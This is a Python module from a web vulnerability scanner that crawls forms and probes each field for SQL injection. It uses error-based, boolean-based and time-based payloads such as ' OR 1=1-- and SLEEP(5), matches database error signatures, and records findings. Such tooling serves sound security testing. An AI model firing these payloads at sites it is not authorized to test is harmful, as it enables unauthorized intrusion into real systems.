"""
asur.modules.sqli_prober
SQL Injection detection via error-based, boolean-based, and time-based probing.

Inspired by Wapiti's mod_sql.py and PayloadsAllTheThings SQLi methodology.
"""
from __future__ import annotations

import asyncio
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

import httpx

from asur.core import logger as log
from asur.core.config import ASUR_ROOT
from asur.modules.crawler import Form

# ---------------------------------------------------------------------------
# DB error signatures (error-based detection)
# ---------------------------------------------------------------------------
DB_ERRORS: dict[str, list[str]] = {
    "MySQL": [
        "you have an error in your sql syntax",
        "warning: mysql",
        "supplied argument is not a valid mysql",
        "mysql_fetch_array()",
        "mysql_num_rows()",
        "mysql_fetch_object()",
        "com.mysql.jdbc.exceptions",
        "you have an error in your sql syntax; check the manual",
    ],
    "PostgreSQL": [
        "pg_query(): query failed",
        "pg_exec() query failed",
        "syntax error at or near",
        "unterminated quoted string at or near",
        "postgresql query failed",
        "ERROR: parser:",
        "ERROR: syntax error",
        "org.postgresql.util.psqlexception",
    ],
    "MSSQL": [
        "microsoft ole db provider for sql server",
        "odbc sql server driver",
        "[microsoft][odbc sql server]",
        "unclosed quotation mark after the character string",
        "microsoft jet database engine",
        "syntax error converting",
        "procedure or function",
        "line 1: incorrect syntax near",
        "microsoft sql server",
        "mssql_query()",
    ],
    "Oracle": [
        "ora-01756", "ora-00933", "ora-00907", "ora-00904", "ora-00942",
        "oracle error", "quoted string not properly terminated",
        "oracle database", "pl/sql:", "ora-01789",
    ],
    "SQLite": [
        "sqlite3::", "sqlite_error", "unrecognized token:",
        "sqlite3.operationalerror", "near syntax",
    ],
    "Generic": [
        "sql syntax error", "database error", "query error",
        "db error", "unknown column", "table or view does not exist",
        "invalid input syntax for type",
    ],
}

# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------

@dataclass
class SQLiFinding:
    form_url: str
    form_action: str
    vulnerable_field: str
    method: str           # error_based | boolean_based | time_based
    payload: str
    db_type: str          # MySQL | PostgreSQL | MSSQL | Oracle | SQLite | unknown
    evidence: str
    severity: str = "critical"
    request_body: str = ""
    response_snippet: str = ""


# ---------------------------------------------------------------------------
# Payload loading
# ---------------------------------------------------------------------------

def _load_payloads(filename: str, fallback: list[str]) -> list[str]:
    path = ASUR_ROOT / "payloads" / filename
    if path.exists():
        lines = [l.strip() for l in path.read_text().splitlines() if l.strip() and not l.startswith("#")]
        if lines:
            return lines
    return fallback

_FALLBACK_ERROR = ["'", '"', "';", "`", "' OR '1'='1", "' OR 1=1--", "1'"]
_FALLBACK_BOOL  = ["' OR 1=1--", "' AND 1=2--", "1 AND 1=1", "1 AND 1=2"]
_FALLBACK_TIME  = ["' AND SLEEP(5)--", "1; SELECT pg_sleep(5)--", "' WAITFOR DELAY '0:0:5'--"]


# ---------------------------------------------------------------------------
# Detection helpers
# ---------------------------------------------------------------------------

def _detect_db_error(body: str) -> tuple[bool, str, str]:
    """Return (found, db_type, evidence_snippet)."""
    lower = body.lower()
    for db, signatures in DB_ERRORS.items():
        for sig in signatures:
            idx = lower.find(sig.lower())
            if idx != -1:
                snippet = body[max(0, idx-50): idx+150]
                return True, db, snippet
    return False, "unknown", ""


def _content_diff_ratio(a: str, b: str) -> float:
    """Simple length-based diff ratio between two response bodies."""
    if not a and not b:
        return 0.0
    max_len = max(len(a), len(b))
    if max_len == 0:
        return 0.0
    return abs(len(a) - len(b)) / max_len


# ---------------------------------------------------------------------------
# HTTP helpers
# ---------------------------------------------------------------------------

async def _submit_form(
    client: httpx.AsyncClient,
    form: Form,
    data: dict[str, str],
) -> tuple[int, str, float]:
    """Submit form, return (status, body, elapsed_seconds)."""
    t0 = time.monotonic()
    try:
        if form.method.upper() == "POST":
            resp = await client.post(form.action, data=data)
        else:
            resp = await client.get(form.action, params=data)
        elapsed = time.monotonic() - t0
        return resp.status_code, resp.text, elapsed
    except Exception:
        return 0, "", time.monotonic() - t0


def _build_data(form: Form, field_name: str, payload: str) -> dict[str, str]:
    """Build form submission dict: inject payload into one field, fill others safely."""
    data: dict[str, str] = {}
    for f in form.fields:
        if f.field_type in ("submit", "button", "image", "reset"):
            continue
        if f.name == field_name:
            data[f.name] = payload
        elif f.field_type == "password":
            data[f.name] = "asur_probe_pass"
        elif f.field_type == "hidden":
            data[f.name] = f.value  # keep CSRF tokens
        else:
            data[f.name] = f.value or "asur_probe"
    return data


# ---------------------------------------------------------------------------
# Main prober
# ---------------------------------------------------------------------------

async def probe_sqli(
    forms: list[Form],
    persister=None,
    scan_id: int = None,
    payloads_dir: Optional[Path] = None,
    time_threshold: float = 4.0,
    concurrency: int = 5,
) -> list[SQLiFinding]:
    """
    Test all injectable form fields for SQL injection.
    Returns list of confirmed SQLiFinding objects.
    """
    error_payloads = _load_payloads("sqli_error.txt", _FALLBACK_ERROR)
    bool_payloads  = _load_payloads("sqli_boolean.txt", _FALLBACK_BOOL)
    time_payloads  = _load_payloads("sqli_time.txt", _FALLBACK_TIME)

    findings: list[SQLiFinding] = []
    sem = asyncio.Semaphore(concurrency)

    async with httpx.AsyncClient(
        timeout=15,
        follow_redirects=True,
        verify=False,
        headers={"User-Agent": "Mozilla/5.0 (Asur Security Scanner)"},
    ) as client:

        for form in forms:
            fields = form.injectable_fields
            if not fields:
                continue

            log.info(f"SQLi probing {form.action} ({len(fields)} fields)")

            for field_obj in fields:
                fname = field_obj.name
                found = False

                # ---- 1. Error-based ----
                async with sem:
                    for payload in error_payloads[:20]:  # cap at 20 to stay sane
                        if found:
                            break
                        data = _build_data(form, fname, payload)
                        _, body, _ = await _submit_form(client, form, data)
                        detected, db_type, evidence = _detect_db_error(body)
                        if detected:
                            f = SQLiFinding(
                                form_url=form.url,
                                form_action=form.action,
                                vulnerable_field=fname,
                                method="error_based",
                                payload=payload,
                                db_type=db_type,
                                evidence=evidence,
                                severity="critical",
                                request_body=str(data),
                                response_snippet=body[:500],
                            )
                            findings.append(f)
                            log.find(f"[red][CRITICAL][/red] SQLi (error-based) on {form.action} field={fname} db={db_type}")
                            if persister and scan_id:
                                persister.add_finding(
                                    scan_id=scan_id,
                                    severity="critical",
                                    category="SQL Injection",
                                    title=f"SQL Injection (Error-Based) [{db_type}]",
                                    url=form.action,
                                    parameter=fname,
                                    evidence=evidence[:300],
                                    detail=f"Payload: {payload}",
                                    module="sqli_prober",
                                )
                            found = True

                if found:
                    continue

                # ---- 2. Boolean-based ----
                async with sem:
                    true_data  = _build_data(form, fname, "' OR 1=1--")
                    false_data = _build_data(form, fname, "' AND 1=2--")
                    _, true_body,  _ = await _submit_form(client, form, true_data)
                    _, false_body, _ = await _submit_form(client, form, false_data)
                    ratio = _content_diff_ratio(true_body, false_body)
                    if ratio > 0.2 and len(true_body) > 100:
                        f = SQLiFinding(
                            form_url=form.url,
                            form_action=form.action,
                            vulnerable_field=fname,
                            method="boolean_based",
                            payload="' OR 1=1-- / ' AND 1=2--",
                            db_type="unknown",
                            evidence=f"Response length diff ratio: {ratio:.2f} (true={len(true_body)}, false={len(false_body)})",
                            severity="high",
                            request_body=str(true_data),
                        )
                        findings.append(f)
                        log.find(f"[yellow][HIGH][/yellow] SQLi (boolean-based) on {form.action} field={fname}")
                        if persister and scan_id:
                            persister.add_finding(
                                scan_id=scan_id,
                                severity="high",
                                category="SQL Injection",
                                title="SQL Injection (Boolean-Based)",
                                url=form.action,
                                parameter=fname,
                                evidence=f.evidence,
                                detail="True/false payload responses differ significantly",
                                module="sqli_prober",
                            )
                        found = True

                if found:
                    continue

                # ---- 3. Time-based ----
                async with sem:
                    # Baseline
                    baseline_data = _build_data(form, fname, "asur_baseline")
                    _, _, baseline_time = await _submit_form(client, form, baseline_data)

                    for payload in time_payloads[:5]:
                        if found:
                            break
                        tdata = _build_data(form, fname, payload)
                        _, _, elapsed = await _submit_form(client, form, tdata)
                        delta = elapsed - baseline_time
                        if delta >= time_threshold:
                            f = SQLiFinding(
                                form_url=form.url,
                                form_action=form.action,
                                vulnerable_field=fname,
                                method="time_based",
                                payload=payload,
                                db_type="unknown",
                                evidence=f"Response delayed {elapsed:.1f}s (baseline {baseline_time:.1f}s, delta {delta:.1f}s)",
                                severity="high",
                                request_body=str(tdata),
                            )
                            findings.append(f)
                            log.find(f"[yellow][HIGH][/yellow] SQLi (time-based) on {form.action} field={fname} delay={delta:.1f}s")
                            if persister and scan_id:
                                persister.add_finding(
                                    scan_id=scan_id,
                                    severity="high",
                                    category="SQL Injection",
                                    title="SQL Injection (Time-Based Blind)",
                                    url=form.action,
                                    parameter=fname,
                                    evidence=f.evidence,
                                    detail=f"Payload caused {delta:.1f}s delay",
                                    module="sqli_prober",
                                )
                            found = True

    log.success(f"SQLi probe complete: {len(findings)} finding(s)")
    return findings


if __name__ == "__main__":
    import sys
    import asyncio as _asyncio
    from asur.modules.crawler import crawl

    async def _main():
        url = sys.argv[1] if len(sys.argv) > 1 else "http://testphp.vulnweb.com"
        log.info(f"Crawling {url} for forms ...")
        _, forms = await crawl(url, max_pages=10, max_depth=2)
        log.info(f"Found {len(forms)} forms, probing for SQLi ...")
        findings = await probe_sqli(forms)
        for f in findings:
            print(f"\n[{f.severity.upper()}] {f.method} on {f.form_action} field={f.vulnerable_field}")
            print(f"  DB: {f.db_type}")
            print(f"  Evidence: {f.evidence[:200]}")

    _asyncio.run(_main())
